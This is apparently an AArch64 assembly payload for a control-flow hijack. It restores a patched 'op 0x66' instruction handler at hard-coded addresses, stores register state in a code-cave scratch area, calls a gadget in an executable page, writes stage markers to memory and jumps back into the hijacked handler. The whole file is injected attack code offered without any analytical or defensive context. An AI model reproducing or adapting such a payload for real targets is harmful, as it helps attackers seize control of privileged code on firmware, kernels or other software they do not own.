.section .text
.global payload
payload:
    /* restore the op 0x66 handler before doing anything else */
    movz x11, #0x02D0
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x4, lsl #32
    movz w12, #0x03E4
    movk w12, #0xAA00, lsl #16
    str  w12, [x11]
    dsb  sy
    ic   iallu
    dsb  sy
    isb

    /* stage 1: payload entered, handler restored */
    movz x9, #0x02C0
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x1111
    movk w10, #0x1111, lsl #16
    str  w10, [x9]

    /* save handler x0/x30 in the free cave scratch, no stack use */
    movz x9, #0x0200
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  x0, [x9]
    str  x30, [x9, #8]

    /* call a plain ret in the same executable page */
    movz x11, #0x2354
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x1, lsl #32
    blr  x11

    /* stage 2: call returned */
    movz x9, #0x02C4
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x2222
    movk w10, #0x2222, lsl #16
    str  w10, [x9]

    /* restore handler x0/x30 */
    movz x9, #0x0200
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    ldr  x0, [x9]
    ldr  x30, [x9, #8]

    /* stage 3: about to resume the handler */
    movz x9, #0x02C8
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x3333
    movk w10, #0x3333, lsl #16
    str  w10, [x9]
    dsb  sy

    /* reproduce the handler's first instruction, then continue at +4 */
    mov  x4, x0
    movz x11, #0x02D4
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x1, lsl #32
    br   x11
